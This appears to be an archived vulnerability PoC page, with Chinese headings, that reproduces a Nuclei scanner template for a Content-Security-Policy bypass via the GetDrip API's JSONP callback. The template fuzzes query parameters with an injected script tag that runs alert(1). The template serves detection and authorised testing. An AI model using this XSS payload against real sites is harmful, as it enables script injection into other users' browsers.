---
title: 'getdrip-api-csp-bypass: Content-Security-Policy Bypass - GetDrip API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: GetDrip API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/getdrip-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cVbkhmCIHFPBhu1EebOnOSdFrPtw_-a9iDOhkZJYM_jgxpTP2SVbHM6v6HV4j0iYwPY-JKet6ymjAdwqAuLCDAu_SKG9No36ATFExmfYEFGGq8biSXZ4CQ
references:
- https://developer.drip.com/
- https://github.com/renniepak/CSPBypass
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://mazinahmed.net/blog/bypassing-csp-by-abusing-jsonp-endpoints/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://cspbypass.com
---

# getdrip-api-csp-bypass: Content-Security-Policy Bypass - GetDrip API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cVbkhmCIHFPBhu1EebOnOSdFrPtw_-a9iDOhkZJYM_jgxpTP2SVbHM6v6HV4j0iYwPY-JKet6ymjAdwqAuLCDAu_SKG9No36ATFExmfYEFGGq8biSXZ4CQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：GetDrip API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: getdrip-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - GetDrip API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,getdrip-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "getdrip.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: getdrip_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.getdrip.com/client/forms/show?callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "getdrip_api_csp_xss == true"
# digest: 4a0a0047304502205e0c6ec509cbe4448cf69171e3672ccf55030e4a3bba224e9e8e6bcb1c30bad80221008f04da8175c511babd7de9cdfb85c260c7c4f9fa8b9c150fa4b62b4568120dd3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_getdrip-api-csp-bypass-content-security-policy-bypass-getdrip-api.yaml`](../../pocs/2025/2025_getdrip-api-csp-bypass-content-security-policy-bypass-getdrip-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/getdrip-api-csp-bypass.yaml
- https://developer.drip.com/
- https://github.com/renniepak/CSPBypass
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://mazinahmed.net/blog/bypassing-csp-by-abusing-jsonp-endpoints/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://cspbypass.com
